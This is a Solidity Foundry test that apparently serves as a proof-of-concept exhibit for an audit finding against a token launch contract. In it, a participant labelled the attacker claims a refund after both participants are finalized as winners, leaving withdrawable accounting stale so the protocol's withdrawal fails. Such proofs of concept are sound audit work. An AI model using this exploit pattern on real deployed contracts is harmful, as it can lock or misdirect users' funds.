// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_455_L00b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();

        bytes32 pid1 = "p1";
        bytes32 pid2 = "p2";
        _participate(pid1, bytes32(uint256(1)), user1, 1000 * 10 ** launch.tokenDecimals());
        _participate(pid2, bytes32(uint256(2)), user2, 500 * 10 ** launch.tokenDecimals());

        // finalize BOTH so withdrawable accounting covers both deposits
        bytes32[] memory winners = new bytes32[](2);
        winners[0] = pid1;
        winners[1] = pid2;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        _victim(testWithdrawalAddress);
        _attacker(user2);
        _protocol(address(launch));
        _measureToken(address(currency));

        _claimRefund(pid2, bytes32(uint256(2)), user2);

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        uint256 balance = currency.balanceOf(address(launch));
        // stale accounting: withdrawable should exceed actual balance after refund
        assertGt(withdrawable, balance, "accounting not stale");

        vm.prank(testWithdrawalAddress);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), withdrawable)
        );
        assertFalse(ok, "withdraw should have failed due to stale accounting");
    }

    function _participate(bytes32 pid, bytes32 uid, address user, uint256 amount) private {
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: uid,
            userAddress: user,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(user);
        currency.approve(address(launch), _getCurrencyAmount(testLaunchGroupId, address(currency), amount));
        launch.participate(r, sig);
        vm.stopPrank();
    }

    function _claimRefund(bytes32 pid, bytes32 uid, address user) private {
        ClaimRefundRequest memory r = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: uid,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.prank(user);
        launch.claimRefund(r, sig);
    }
}
